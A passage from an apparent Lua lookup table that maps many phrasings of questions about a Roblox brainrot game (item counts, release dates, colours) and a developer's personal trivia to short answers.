    ["hardest brainrot to get in the game"] = "spyderelephant",
    ["hardest brainrot to obtain"] = "spyderelephant",
    ["hardest to get"] = "spyderelephant",
    ["hated game"] = "growagarden",
    ["hated group"] = "secretverse",
    ["hated person"] = "secretlokii",
    ["hated studio"] = "secretverse",
    ["hauntedfuse"] = "hauntedfuse",
    ["he began making games on roblox in"] = "2013",
    ["he began making games on roblox in 2013"] = "2013",
    ["he began making games on roblox in 2013 release year"] = "2013",
    ["he began making games on roblox in 2013 year"] = "2013",
    ["he began making games on roblox in release year"] = "2013",
    ["he began making games on roblox in year"] = "2013",
    ["headless"] = "headlesshorseman",
    ["headless horseman added"] = "february2026",
    ["headless horseman color"] = "black",
    ["headless horseman date"] = "february2026",
    ["headless horseman day"] = "1",
    ["headless horseman month"] = "february",
    ["headless horseman release"] = "february2026",
    ["headless horseman release date"] = "february2026",
    ["headless horseman release day"] = "1",
    ["headless horseman release month"] = "february",
    ["headless horseman release year"] = "2026",
    ["headless horseman released"] = "february2026",
    ["headless horseman year"] = "2026",
    ["headlesshorseman"] = "headlesshorseman",
    ["headlesshorseman date"] = "february2026",
    ["headlesshorseman day"] = "1",
    ["headlesshorseman month"] = "february",
    ["headlesshorseman release"] = "february2026",
    ["headlesshorseman release date"] = "february2026",
    ["headlesshorseman release day"] = "1",
    ["headlesshorseman release month"] = "february",
    ["headlesshorseman release year"] = "2026",
    ["headlesshorseman year"] = "2026",
    ["hello"] = "hello",
    ["hey"] = "hey",
    ["hi"] = "hi",
    ["highest mutation"] = "crystal",
    ["his favorite game is fortnite"] = "fortnite",
    ["his favourite game is fortnite"] = "fortnite",
    ["his roblox avatar color"] = "red",
    ["horseman"] = "HeadlessHorseman",
    ["hotspotsitos"] = "losnooomyhotspotsitos",
    ["how many 1 1"] = "155",
    ["how many 1 of 1"] = "155",
    ["how many 1 of 1 brainrots"] = "155",
    ["how many 1 of 1 brainrots exist"] = "155",
    ["how many 1 of 1 exist"] = "155",
    ["how many 1 of 1s"] = "155",
    ["how many 1 of 1s brainrots"] = "155",
    ["how many 1 of 1s brainrots exist"] = "155",
    ["how many 1 of 1s exist"] = "155",
    ["how many 1of1"] = "155",
    ["how many 1of1 brainrots"] = "155",
    ["how many 1of1 brainrots exist"] = "155",
    ["how many 1of1 exist"] = "155",
    ["how many 1of1s"] = "155",
    ["how many 1of1s brainrots"] = "155",
    ["how many 1of1s brainrots exist"] = "155",
    ["how many 1of1s exist"] = "155",
    ["how many are there 1 of 1 brainrots"] = "155",
    ["how many are there 1 of 1s brainrots"] = "155",
    ["how many base strawberry elephant exist"] = "1277",
    ["how many base strawberry elephants exist"] = "1277",
    ["how many crystal strawberry elephant exist"] = "1",
    ["how many crystal strawberry elephants exist"] = "1",
    ["how many diamond strawberry elephant exist"] = "263",
    ["how many diamond strawberry elephants exist"] = "263",
    ["how many gold strawberry elephant exist"] = "565",
    ["how many gold strawberry elephants exist"] = "565",
    ["how many is there 1 of 1"] = "155",
    ["how many is there 1 of 1 brainrots"] = "155",
    ["how many is there 1 of 1s"] = "155",
    ["how many is there 1 of 1s brainrots"] = "155",
    ["how many is there one of one brainrots"] = "155",
    ["how many normal strawberry elephant exist"] = "1277",
    ["how many normal strawberry elephants exist"] = "1277",
    ["how many one of one"] = "155",
    ["how many one of one brainrots"] = "155",
    ["how many one of ones"] = "155",
    ["how many rainbow strawberry elephant exist"] = "87",
    ["how many rainbow strawberry elephants exist"] = "87",
    ["how many strawberry elephant exist"] = "2348",
    ["how many strawberry elephant exists"] = "2348",
    ["how many strawberry elephant in the game exist"] = "2348",
    ["how many strawberry elephant that exist"] = "2348",
    ["how many strawberry elephants exist"] = "2348",
    ["how many strawberry elephants exists"] = "2348",
    ["how many strawberry elephants in the game exist"] = "2348",
    ["how many strawberry elephants that exist"] = "2348",
    ["how many total 1 of 1"] = "155",
    ["how many total 1 of 1 brainrots exist"] = "155",
    ["how many total 1 of 1s"] = "155",
    ["how many total 1 of 1s exist"] = "155",
    ["how many total strawberry elephant exist"] = "2348",
    ["how many total strawberry elephants exist"] = "2348",
    ["how much 1 1"] = "155",
    ["how much 1 of 1"] = "155",
    ["how much 1 of 1 brainrots"] = "155",
    ["how much 1 of 1 exist"] = "155",
    ["how much 1 of 1s"] = "155",
    ["how much 1 of 1s brainrots"] = "155",
    ["how much 1 of 1s exist"] = "155",
    ["how much 1of1"] = "155",
    ["how much 1of1 brainrots"] = "155",
    ["how much 1of1 exist"] = "155",
    ["how much 1of1s"] = "155",
    ["how much 1of1s brainrots"] = "155",
    ["how much 1of1s exist"] = "155",
    ["how much are there 1 of 1 brainrots"] = "155",
    ["how much are there 1 of 1s brainrots"] = "155",
    ["how much is there 1 of 1"] = "155",
    ["how much is there 1 of 1 brainrots"] = "155",
    ["how much is there 1 of 1s"] = "155",
    ["how much is there 1 of 1s brainrots"] = "155",
    ["how much is there 1of1 brainrots"] = "155",
    ["how much is there 1of1s brainrots"] = "155",
    ["how much is there one of one brainrots"] = "155",
    ["how much one of one"] = "155",
    ["how much one of one brainrots"] = "155",
    ["how much one of ones"] = "155",
    ["how much weigh"] = "250",
    ["how old"] = "24",
    ["howdy"] = "howdy",
    ["hydra"] = "hydraserpent",
    ["hydra bunny color"] = "white",
    ["hydra dragon cannelloni color"] = "yellow",
    ["hydra serpent"] = "hydraserpent",
    ["hydra serpent color"] = "green",
    ["hydrabunny"] = "hydrabunny",
    ["hydrabunnyegg"] = "hydrabunnyegg",
    ["hydradragon"] = "hydradragoncannelloni",
    ["hydradragoncannelloni"] = "yellow",
    ["hydrarabbit"] = "hydrabunny",
    ["hydraserpent"] = "hydraserpent",
    ["i am a competitive player at"] = "valorant",
    ["i am a competitive player at valorant"] = "valorant",
    ["i am competitive at"] = "valorant",
    ["i am competitive player at"] = "valorant",
    ["i am competitive player at valorant"] = "valorant",
    ["i began making games"] = "2013",
    ["i began making games in roblox"] = "2013",
    ["i began making games in roblox release year"] = "2013",
    ["i began making games in roblox year"] = "2013",
    ["i began making games on roblox"] = "2013",
    ["i began making games on roblox in"] = "2013",
    ["i began making games on roblox in 2013"] = "2013",
    ["i began making games on roblox in 2013 release year"] = "2013",
    ["i began making games on roblox in 2013 year"] = "2013",
    ["i began making games on roblox in release year"] = "2013",
    ["i began making games on roblox in year"] = "2013",
    ["i began making games on roblox release year"] = "2013",
    ["i began making games on roblox year"] = "2013",
    ["i began making games release year"] = "2013",
    ["i began making games year"] = "2013",
    ["i love to play"] = "fortnite",
    ["i started making games"] = "2013",
    ["i started making games in roblox"] = "2013",
    ["i started making games in roblox release year"] = "2013",
    ["i started making games in roblox year"] = "2013",
    ["i started making games on roblox"] = "2013",
    ["i started making games on roblox in"] = "2013",
    ["i started making games on roblox in 2013"] = "2013",
    ["i started making games on roblox in 2013 release year"] = "2013",
    ["i started making games on roblox in 2013 year"] = "2013",
    ["i started making games on roblox in release year"] = "2013",
    ["i started making games on roblox in year"] = "2013",
    ["i started making games on roblox release year"] = "2013",
    ["i started making games on roblox year"] = "2013",
    ["i started making games release year"] = "2013",
    ["i started making games year"] = "2013",
    ["icedragon"] = "blue",
    ["incubator machine"] = "april2026",
    ["incubator machine date"] = "april2026",
    ["incubator machine day"] = "4",
    ["incubator machine month"] = "april",
    ["incubator machine release"] = "april2026",
    ["incubator machine release date"] = "april2026",
    ["incubator machine release day"] = "4",
    ["incubator machine release month"] = "april",
    ["incubator machine release year"] = "2026",
    ["incubator machine year"] = "2026",
    ["indonesia"] = "indonesia",
    ["indonesia trait"] = "indonesia",
    ["indonesia trait date"] = "june2025",
    ["indonesia trait month"] = "june",
    ["indonesia trait release"] = "june2025",
    ["indonesia trait release date"] = "june2025",
    ["indonesia trait release month"] = "june",
    ["indonesia trait release year"] = "2025",
    ["indonesia trait year"] = "2025",
    ["iphone"] = "iphone",
    ["jack o lantern trait"] = "jackolantern",
    ["jack o lantern trait date"] = "october2025",
    ["jack o lantern trait month"] = "october",
    ["jack o lantern trait release"] = "october2025",
    ["jack o lantern trait release date"] = "october2025",
    ["jack o lantern trait release month"] = "october",
    ["jack o lantern trait release year"] = "2025",
    ["jack o lantern trait year"] = "2025",
    ["jackolantern"] = "jackolantern",
    ["jackolantern trait"] = "jackolantern",
    ["jackolantern trait date"] = "october2025",
    ["jackolantern trait month"] = "october",
    ["jackolantern trait release"] = "october2025",
    ["jackolantern trait release date"] = "october2025",
    ["jackolantern trait release month"] = "october",
    ["jackolantern trait release year"] = "2025",
    ["jackolantern trait year"] = "2025",
    ["jandel"] = "jandel",
    ["job ritual"] = "job",
    ["job sahur ritual"] = "job",
    ["jobapplication"] = "jobapplication",
    ["john pork added"] = "may2026",
    ["john pork color"] = "pink",
    ["john pork date"] = "may2026",
    ["john pork day"] = "1",
    ["john pork month"] = "may",
    ["john pork release"] = "may2026",
    ["john pork release date"] = "may2026",
    ["john pork release day"] = "1",
    ["john pork release month"] = "may",
    ["john pork release year"] = "2026",
    ["john pork released"] = "may2026",
    ["john pork year"] = "2026",
    ["johnpork"] = "johnpork",
    ["johnpork date"] = "may2026",
    ["johnpork day"] = "1",
    ["johnpork month"] = "may",
    ["johnpork release"] = "may2026",
    ["johnpork release date"] = "may2026",
    ["johnpork release day"] = "1",
    ["johnpork release month"] = "may",
    ["johnpork release year"] = "2026",
    ["johnpork year"] = "2026",
    ["kraken"] = "red",
    ["kraken color"] = "red",
    ["la cucaracha"] = "lacucaracha",
    ["la secret combinasion"] = "lasecretcombinasion",
    ["la taco combinasion"] = "latacocombinasion",
    ["lacucaracha"] = "lacucaracha",
    ["lafusemachine"] = "lafusemachine",
    ["lasecretcombinasion"] = "lasecretcombinasion",
    ["last craft"] = "cybercraft",
    ["last craft date"] = "april2026",
    ["last craft day"] = "18",
    ["last craft in game"] = "cybercraft",
    ["last craft in sab"] = "cybercraft",
    ["last craft in the game"] = "cybercraft",
    ["last craft machine"] = "cybercraft",
    ["last craft machine date"] = "april2026",
    ["last craft machine day"] = "18",
    ["last craft machine in game"] = "cybercraft",
    ["last craft machine in sab"] = "cybercraft",
    ["last craft machine in the game"] = "cybercraft",
    ["last craft machine month"] = "april",
    ["last craft machine release"] = "april2026",
    ["last craft machine release date"] = "april2026",
    ["last craft machine release day"] = "18",
    ["last craft machine release month"] = "april",
    ["last craft machine release year"] = "2026",
    ["last craft machine year"] = "2026",
    ["last craft month"] = "april",
    ["last craft release"] = "april2026",
    ["last craft release date"] = "april2026",
    ["last craft release day"] = "18",
    ["last craft release month"] = "april",
    ["last craft release year"] = "2026",
    ["last craft year"] = "2026",
    ["last fuse"] = "rainbowfuse",
    ["last fuse date"] = "june2025",
    ["last fuse day"] = "21",
    ["last fuse machine"] = "rainbowfuse",
    ["last fuse machine date"] = "june2025",
    ["last fuse machine day"] = "21",
    ["last fuse machine month"] = "june",
    ["last fuse machine release"] = "june2025",
    ["last fuse machine release date"] = "june2025",
    ["last fuse machine release day"] = "21",
    ["last fuse machine release month"] = "june",
    ["last fuse machine release year"] = "2025",
    ["last fuse machine year"] = "2025",
    ["last fuse month"] = "june",
    ["last fuse release"] = "june2025",
    ["last fuse release date"] = "june2025",
    ["last fuse release day"] = "21",
    ["last fuse release month"] = "june",
    ["last fuse release year"] = "2025",
    ["last fuse year"] = "2025",
    ["last host admin abuse"] = "jandel",
    ["last mutation"] = "crystal",
    ["last name"] = "brakta",
    ["last person admin abuse"] = "jandel",
    ["last ritual"] = "money",
    ["last taco"] = "latacocombinasion",
    ["last taco brainrot"] = "latacocombinasion",
    ["last taco secret"] = "chipsoandqueso",
    ["lataco"] = "LaTacoCombinasion",
    ["latacocombinasion"] = "latacocombinasion",
    ["latest base"] = "emperor",
    ["latest base skin"] = "1of1",
    ["latest brainrot"] = "hydraserpent",
    ["latest brainrot last saturday"] = "orchidox",
    ["latest brainrot last week"] = "orchidox",
    ["latest craft"] = "cybercraft",
    ["latest craft date"] = "april2026",
    ["latest craft day"] = "18",
    ["latest craft machine"] = "cybercraft",
    ["latest craft machine date"] = "april2026",
    ["latest craft machine day"] = "18",
    ["latest craft machine month"] = "april",
    ["latest craft machine release"] = "april2026",
    ["latest craft machine release date"] = "april2026",
    ["latest craft machine release day"] = "18",
    ["latest craft machine release month"] = "april",
    ["latest craft machine release year"] = "2026",
    ["latest craft machine year"] = "2026",
    ["latest craft month"] = "april",
    ["latest craft release"] = "april2026",
    ["latest craft release date"] = "april2026",
    ["latest craft release day"] = "18",
    ["latest craft release month"] = "april",
    ["latest craft release year"] = "2026",
    ["latest craft year"] = "2026",
    ["latest fuse"] = "rainbowfuse",
    ["latest fuse date"] = "june2025",
    ["latest fuse day"] = "21",
    ["latest fuse machine"] = "rainbowfuse",
    ["latest fuse machine date"] = "june2025",
    ["latest fuse machine day"] = "21",
    ["latest fuse machine month"] = "june",
    ["latest fuse machine release"] = "june2025",
    ["latest fuse machine release date"] = "june2025",
    ["latest fuse machine release day"] = "21",
    ["latest fuse machine release month"] = "june",
    ["latest fuse machine release year"] = "2025",
    ["latest fuse machine year"] = "2025",
    ["latest fuse month"] = "june",
    ["latest fuse release"] = "june2025",
    ["latest fuse release date"] = "june2025",
    ["latest fuse release day"] = "21",
    ["latest fuse release month"] = "june",
    ["latest fuse release year"] = "2025",
    ["latest fuse year"] = "2025",
    ["latest mythical creature brainrot"] = "hydraserpent",
    ["latest ritual"] = "money",
    ["latest snake"] = "hydraserpent",
    ["latest snake brainrot"] = "hydraserpent",
    ["latest taco secret"] = "chipsoandqueso",
    ["lava"] = "lava",
    ["lava mutation"] = "lava",
    ["lava mutation date"] = "july2025",
    ["lava mutation day"] = "25",
    ["lava mutation month"] = "july",
    ["lava mutation release"] = "july2025",
    ["lava mutation release date"] = "july2025",
    ["lava mutation release day"] = "25",
    ["lava mutation release month"] = "july",
    ["lava mutation release year"] = "2025",
    ["lava mutation year"] = "2025",
    ["lavacca"] = "lavaccasaturnosaturnita",
    ["lavacca saturno saturnita"] = "lavaccasaturnosaturnita",
    ["lavaccasaturno"] = "LaVaccaSaturnoSaturnita",
    ["lavaccasaturnosaturnita"] = "lavaccasaturnosaturnita",
    ["lavaka"] = "lavaccasaturnosaturnita",
    ["lavaka saturno saturnita"] = "lavaccasaturnosaturnita",
    ["lavakasaturnosaturnita"] = "lavaccasaturnosaturnita",
    ["least exist brainrot"] = "polaroidini",
    ["least fav brainrot"] = "raccoonijandelini",
    ["least fav game"] = "growagarden",
    ["least fav group"] = "secretverse",
    ["least fav person"] = "secretlokii",
    ["least fav studio"] = "secretverse",
    ["least favorite brain"] = "raccoonijandelini",
    ["least favorite brainrot"] = "raccoonijandelini",
    ["least favorite game"] = "growagarden",
    ["least favorite group"] = "secretverse",
    ["least favorite person"] = "secretlokii",
    ["least favorite studio"] = "secretverse",
    ["least favourite brainrot"] = "raccoonijandelini",
    ["least favourite game"] = "growagarden",
    ["least favourite group"] = "secretverse",
    ["least favourite person"] = "secretlokii",
    ["least favourite studio"] = "secretverse",
    ["lightning"] = "lightning",
    ["live"] = "usa",
    ["los burritos"] = "losburritos",
    ["los chihuaninis"] = "loschihuaninis",
    ["los cucarachas"] = "loscucarachas",
    ["los noo my hotspotsitos"] = "losnooomyhotspotsitos",
    ["los nooo my hotspotsitos"] = "losnooomyhotspotsitos",
    ["los puggies"] = "lospuggies",
    ["los quesadillas"] = "losquesadillas",
    ["los taco block"] = "november2025",
    ["los taco block date"] = "november2025",
    ["los taco block day"] = "18",
    ["los taco block month"] = "november",
    ["los taco block release"] = "november2025",
    ["los taco block release date"] = "november2025",
    ["los taco block release day"] = "18",
    ["los taco block release month"] = "november",
    ["los taco block release year"] = "2025",
    ["los taco block year"] = "2025",
    ["los taco blocks"] = "november2025",
    ["los taco blocks date"] = "november2025",
    ["los taco blocks day"] = "18",
    ["los taco blocks month"] = "november",
    ["los taco blocks release"] = "november2025",
    ["los taco blocks release date"] = "november2025",
    ["los taco blocks release day"] = "18",
    ["los taco blocks release month"] = "november",
    ["los taco blocks release year"] = "2025",
    ["los taco blocks year"] = "2025",
    ["los tacoritas"] = "lostacoritas",
    ["los tipi tacos"] = "lostipitacos",
    ["los trader"] = "june2026",
    ["los trader date"] = "june2026",
    ["los trader day"] = "11",
    ["los trader month"] = "june",
    ["los trader release"] = "june2026",
    ["los trader release date"] = "june2026",
    ["los trader release day"] = "11",
    ["los trader release month"] = "june",
    ["los trader release year"] = "2026",
    ["los trader year"] = "2026",
    ["los traders"] = "june2026",
    ["los traders date"] = "june2026",
    ["los traders day"] = "11",
    ["los traders month"] = "june",
    ["los traders release"] = "june2026",
    ["los traders release date"] = "june2026",
    ["los traders release day"] = "11",
    ["los traders release month"] = "june",
    ["los traders release year"] = "2026",
    ["los traders year"] = "2026",
    ["losburritos"] = "losburritos",
    ["loschihuaninis"] = "loschihuaninis",
    ["loscucarachas"] = "loscucarachas",
    ["losdragons"] = "yellow",
    ["losnooomyhotspotsitos"] = "losnooomyhotspotsitos",
    ["lospuggies"] = "lospuggies",
    ["losquesadillas"] = "losquesadillas",
    ["lostacoritas"] = "lostacoritas",
    ["lostipitacos"] = "lostipitacos",
    ["love love bear color"] = "red",
    ["love play"] = "fortnite",
    ["lovebear"] = "lovelovebear",
    ["lovelove"] = "lovelovebear",
    ["lovelovebear"] = "red",
    ["loves play"] = "fortnite",
    ["lowest brainrot"] = "noobinipizzanini",
    ["lowest count brainrot"] = "polaroidini",
    ["lowest exist brainrot"] = "polaroidini",
    ["lowest exist count brainrot"] = "polaroidini",
    ["lowest taco merchant"] = "burritobat",
    ["lucky"] = "lucky",
    ["lucky block"] = "july2025",
    ["lucky block date"] = "july2025",
    ["lucky block day"] = "12",
    ["lucky block month"] = "july",
    ["lucky block release"] = "july2025",
    ["lucky block release date"] = "july2025",
    ["lucky block release day"] = "12",
    ["lucky block release month"] = "july",
    ["lucky block release year"] = "2025",
    ["lucky block year"] = "2025",
    ["lucky blocks"] = "july2025",
    ["lucky blocks date"] = "july2025",
    ["lucky blocks day"] = "12",
    ["lucky blocks month"] = "july",
    ["lucky blocks release"] = "july2025",
    ["lucky blocks release date"] = "july2025",
    ["lucky blocks release day"] = "12",
    ["lucky blocks release month"] = "july",
    ["lucky blocks release year"] = "2025",
    ["lucky blocks year"] = "2025",
    ["lucky matg"] = "secretlokii",
    ["lucky pot trait"] = "lucky",
    ["lucky pot trait date"] = "january2026",
    ["lucky pot trait month"] = "january",
    ["lucky pot trait release"] = "january2026",
    ["lucky pot trait release date"] = "january2026",
    ["lucky pot trait release month"] = "january",
    ["lucky pot trait release year"] = "2026",
    ["lucky pot trait year"] = "2026",
    ["lucky trait"] = "lucky",
    ["lucky trait date"] = "january2026",
    ["lucky trait month"] = "january",
    ["lucky trait release"] = "january2026",
    ["lucky trait release date"] = "january2026",
    ["lucky trait release month"] = "january",
    ["lucky trait release year"] = "2026",
    ["lucky trait year"] = "2026",
    ["luckymatg"] = "secretlokii",
    ["making games"] = "2013",
    ["making games in roblox"] = "2013",
    ["making games in roblox release year"] = "2013",
    ["making games in roblox year"] = "2013",
    ["making games on roblox"] = "2013",
    ["making games on roblox release year"] = "2013",
    ["making games on roblox year"] = "2013",
    ["making games release year"] = "2013",
    ["making games roblox"] = "2013",
    ["making games year"] = "2013",
    ["mariachi"] = "mariachicorazoni",
    ["mariachi corazoni"] = "mariachicorazoni",
    ["mariachicorazoni"] = "mariachicorazoni",
    ["material of spyder elephant"] = "silver",
    ["matteohat"] = "matteohat",
    ["meowl"] = "meowl",
    ["meowl added"] = "october2025",
    ["meowl color"] = "white",
    ["meowl date"] = "october2025",
    ["meowl day"] = "1",
    ["meowl month"] = "october",
    ["meowl release"] = "october2025",
    ["meowl release date"] = "october2025",
    ["meowl release day"] = "1",
    ["meowl release month"] = "october",
    ["meowl release year"] = "2025",
    ["meowl released"] = "october2025",
    ["meowl year"] = "2025",
    ["middle name"] = "brakta",
    ["moby"] = "capitanomoby",
    ["molten mutation"] = "lava",
    ["molten mutation date"] = "july2025",
    ["molten mutation day"] = "25",
    ["molten mutation month"] = "july",
    ["molten mutation release"] = "july2025",
    ["molten mutation release date"] = "july2025",
    ["molten mutation release day"] = "25",
    ["molten mutation release month"] = "july",
    ["molten mutation release year"] = "2025",
    ["molten mutation year"] = "2025",
    ["money"] = "money",
    ["money money puggy"] = "moneymoneypuggy",
    ["money money puggy ritual"] = "money",
    ["money ritual"] = "money",
    ["moneymoneypuggy"] = "moneymoneypuggy",
    ["moneyritual"] = "money",
    ["month birthday"] = "february",
    ["month born"] = "february",
    ["month headless horseman"] = "february",
    ["month john pork"] = "may",
    ["month meowl"] = "october",
    ["month skibidi toilet"] = "december",
    ["month spyder elephant"] = "may",
    ["month strawberry elephant"] = "august",
    ["month when headless horseman released"] = "february",
    ["month when john pork released"] = "may",
    ["month when meowl released"] = "october",
    ["month when skibidi toilet released"] = "december",
    ["month when spyder elephant released"] = "may",
    ["month when strawberry elephant released"] = "august",
    ["most best brainrot added today"] = "lupaandlipa",
    ["most best brainrot in todays admin abuse"] = "lupaandlipa",
    ["most best brainrot in todays update"] = "lupaandlipa",
    ["most best brainrot that was added today"] = "lupaandlipa",
    ["most expensive"] = "spyderelephant",
    ["most expensive item i have"] = "spyderchain",
    ["most expensive item that i have"] = "spyderchain",
    ["most expensive taco"] = "latacocombinasion",
    ["most expensive taco merchant"] = "sammynitruckini",
    ["most op"] = "hydraserpent",
    ["most op admin abuse brainrot"] = "lupaandlipa",
    ["most op base skin in todays admin abuse"] = "1of1",
    ["most op base skin in todays update"] = "1of1",
    ["most op base skin released today"] = "1of1",
    ["most op base skin that was added recently"] = "1of1",
    ["most op base skin that was released today"] = "1of1",
    ["most op bee lucky"] = "orchidox",
    ["most op bee lucky block"] = "orchidox",
    ["most op bee lucky block brainrot"] = "orchidox",
    ["most op bee lucky block brainrot date"] = "august2026",
    ["most op bee lucky block brainrot day"] = "22",
    ["most op bee lucky block brainrot month"] = "august",
    ["most op bee lucky block brainrot release"] = "august2026",
    ["most op bee lucky block brainrot release date"] = "august2026",
    ["most op bee lucky block brainrot release day"] = "22",
    ["most op bee lucky block brainrot release month"] = "august",
    ["most op bee lucky block brainrot release year"] = "2026",
    ["most op bee lucky block brainrot year"] = "2026",
    ["most op brainrot"] = "lupaandlipa",
    ["most op brainrot added"] = "orchidox",
    ["most op brainrot added date"] = "august2026",
    ["most op brainrot added day"] = "22",
    ["most op brainrot added in today update"] = "lupaandlipa",
    ["most op brainrot added in todays admin abuse"] = "lupaandlipa",
    ["most op brainrot added in todays update"] = "lupaandlipa",
    ["most op brainrot added last saturday"] = "orchidox",
    ["most op brainrot added last week"] = "orchidox",
    ["most op brainrot added month"] = "august",
    ["most op brainrot added recently"] = "orchidox",
    ["most op brainrot added recently date"] = "august2026",
    ["most op brainrot added recently day"] = "22",
    ["most op brainrot added recently month"] = "august",
    ["most op brainrot added recently release"] = "august2026",
    ["most op brainrot added recently release date"] = "august2026",
    ["most op brainrot added recently release day"] = "22",
    ["most op brainrot added recently release month"] = "august",
    ["most op brainrot added recently release year"] = "2026",
    ["most op brainrot added recently year"] = "2026",
    ["most op brainrot added release"] = "august2026",
    ["most op brainrot added release date"] = "august2026",
    ["most op brainrot added release day"] = "22",
    ["most op brainrot added release month"] = "august",
    ["most op brainrot added release year"] = "2026",
    ["most op brainrot added today"] = "lupaandlipa",
    ["most op brainrot added year"] = "2026",
    ["most op brainrot date"] = "august2026",
    ["most op brainrot day"] = "22",
    ["most op brainrot from bee lucky"] = "orchidox",
    ["most op brainrot from bee lucky block"] = "orchidox",
    ["most op brainrot from bee lucky block date"] = "august2026",
    ["most op brainrot from bee lucky block day"] = "22",
    ["most op brainrot from bee lucky block month"] = "august",
    ["most op brainrot from bee lucky block release"] = "august2026",
    ["most op brainrot from bee lucky block release date"] = "august2026",
    ["most op brainrot from bee lucky block release day"] = "22",
    ["most op brainrot from bee lucky block release month"] = "august",
    ["most op brainrot from bee lucky block release year"] = "2026",
    ["most op brainrot from bee lucky block year"] = "2026",
    ["most op brainrot from the bee lucky block"] = "orchidox",
    ["most op brainrot in admin abuse"] = "lupaandlipa",
    ["most op brainrot in bee lucky"] = "orchidox",
    ["most op brainrot in bee lucky block"] = "orchidox",
    ["most op brainrot in bee lucky block date"] = "august2026",
    ["most op brainrot in bee lucky block day"] = "22",
    ["most op brainrot in bee lucky block month"] = "august",
    ["most op brainrot in bee lucky block release"] = "august2026",
    ["most op brainrot in bee lucky block release date"] = "august2026",
    ["most op brainrot in bee lucky block release day"] = "22",
    ["most op brainrot in bee lucky block release month"] = "august",
    ["most op brainrot in bee lucky block release year"] = "2026",
    ["most op brainrot in bee lucky block year"] = "2026",
    ["most op brainrot in the bee lucky block"] = "orchidox",
    ["most op brainrot in todays admin abuse"] = "lupaandlipa",
    ["most op brainrot in todays update"] = "lupaandlipa",
    ["most op brainrot month"] = "august",
    ["most op brainrot recently"] = "lupaandlipa",
    ["most op brainrot recently date"] = "august2026",
    ["most op brainrot recently day"] = "22",
    ["most op brainrot recently month"] = "august",
    ["most op brainrot recently release"] = "august2026",
    ["most op brainrot recently release date"] = "august2026",
    ["most op brainrot recently release day"] = "22",
    ["most op brainrot recently release month"] = "august",
    ["most op brainrot recently release year"] = "2026",
    ["most op brainrot recently year"] = "2026",
    ["most op brainrot release"] = "august2026",
    ["most op brainrot release date"] = "august2026",
    ["most op brainrot release day"] = "22",
    ["most op brainrot release month"] = "august",
    ["most op brainrot release year"] = "2026",
    ["most op brainrot released"] = "orchidox",
    ["most op brainrot released date"] = "august2026",
    ["most op brainrot released day"] = "22",
    ["most op brainrot released last saturday"] = "orchidox",
    ["most op brainrot released last week"] = "orchidox",
    ["most op brainrot released month"] = "august",
    ["most op brainrot released recently"] = "orchidox",
    ["most op brainrot released recently date"] = "august2026",
    ["most op brainrot released recently day"] = "22",
    ["most op brainrot released recently month"] = "august",
    ["most op brainrot released recently release"] = "august2026",
    ["most op brainrot released recently release date"] = "august2026",
    ["most op brainrot released recently release day"] = "22",
    ["most op brainrot released recently release month"] = "august",
    ["most op brainrot released recently release year"] = "2026",
    ["most op brainrot released recently year"] = "2026",
    ["most op brainrot released release"] = "august2026",
    ["most op brainrot released release date"] = "august2026",
    ["most op brainrot released release day"] = "22",
    ["most op brainrot released release month"] = "august",
    ["most op brainrot released release year"] = "2026",
    ["most op brainrot released year"] = "2026",
    ["most op brainrot that was added"] = "orchidox",
    ["most op brainrot that was added date"] = "august2026",
    ["most op brainrot that was added day"] = "22",
    ["most op brainrot that was added in today update"] = "lupaandlipa",
    ["most op brainrot that was added in todays admin abuse"] = "lupaandlipa",
    ["most op brainrot that was added in todays update"] = "lupaandlipa",
    ["most op brainrot that was added month"] = "august",
    ["most op brainrot that was added recently"] = "orchidox",
    ["most op brainrot that was added recently date"] = "august2026",
    ["most op brainrot that was added recently day"] = "22",
    ["most op brainrot that was added recently month"] = "august",
    ["most op brainrot that was added recently release"] = "august2026",
    ["most op brainrot that was added recently release date"] = "august2026",
    ["most op brainrot that was added recently release day"] = "22",
    ["most op brainrot that was added recently release month"] = "august",
    ["most op brainrot that was added recently release year"] = "2026",
    ["most op brainrot that was added recently year"] = "2026",
    ["most op brainrot that was added release"] = "august2026",
    ["most op brainrot that was added release date"] = "august2026",
    ["most op brainrot that was added release day"] = "22",
    ["most op brainrot that was added release month"] = "august",
    ["most op brainrot that was added release year"] = "2026",
    ["most op brainrot that was added today"] = "lupaandlipa",
    ["most op brainrot that was added year"] = "2026",
    ["most op brainrot that was released"] = "orchidox",
    ["most op brainrot that was released date"] = "august2026",
    ["most op brainrot that was released day"] = "22",
    ["most op brainrot that was released month"] = "august",
    ["most op brainrot that was released recently"] = "orchidox",
    ["most op brainrot that was released recently date"] = "august2026",
    ["most op brainrot that was released recently day"] = "22",
    ["most op brainrot that was released recently month"] = "august",
    ["most op brainrot that was released recently release"] = "august2026",
    ["most op brainrot that was released recently release date"] = "august2026",
    ["most op brainrot that was released recently release day"] = "22",
    ["most op brainrot that was released recently release month"] = "august",
    ["most op brainrot that was released recently release year"] = "2026",
    ["most op brainrot that was released recently year"] = "2026",
    ["most op brainrot that was released release"] = "august2026",
    ["most op brainrot that was released release date"] = "august2026",
    ["most op brainrot that was released release day"] = "22",
    ["most op brainrot that was released release month"] = "august",
    ["most op brainrot that was released release year"] = "2026",
    ["most op brainrot that was released year"] = "2026",
    ["most op brainrot today"] = "lupaandlipa",
    ["most op brainrot year"] = "2026",
    ["mutation i like the most"] = "galaxy",
    ["mutation i love"] = "galaxy",
    ["mutation sammy likes the most"] = "galaxy",
    ["mutation sammy loves"] = "galaxy",
    ["mutation that looks best on meowl"] = "cyber",
    ["mutation that looks the best on meowl"] = "cyber",
    ["my 2nd name"] = "brakta",
    ["my 2nd name is"] = "brakta",
    ["my 2nd name is brakta"] = "brakta",
    ["my avatar car"] = "red",
    ["my avatar color"] = "red",
    ["my body skin color"] = "yellow",
    ["my car color"] = "red",
    ["my cat"] = "nova",
    ["my cat name"] = "nova",
    ["my cats name"] = "nova",
    ["my chain"] = "spyderchain",
    ["my chain name"] = "spyderchain",
    ["my color of my avatar"] = "red",
    ["my dog"] = "rocky",
    ["my dog name"] = "rocky",
    ["my dogs name"] = "rocky",
    ["my enemy"] = "jandel",
    ["my fav mutation"] = "galaxy",
    ["my fav mutation date"] = "august2025",
    ["my fav mutation day"] = "23",
    ["my fav mutation month"] = "august",
    ["my fav mutation release"] = "august2025",
    ["my fav mutation release date"] = "august2025",
    ["my fav mutation release day"] = "23",
    ["my fav mutation release month"] = "august",
    ["my fav mutation release year"] = "2025",
    ["my fav mutation year"] = "2025",
    ["my fav number"] = "67",
    ["my fav visual mutation for meowl"] = "cyber",
    ["my favorite game"] = "fortnite",
    ["my favorite game is fortnite"] = "fortnite",
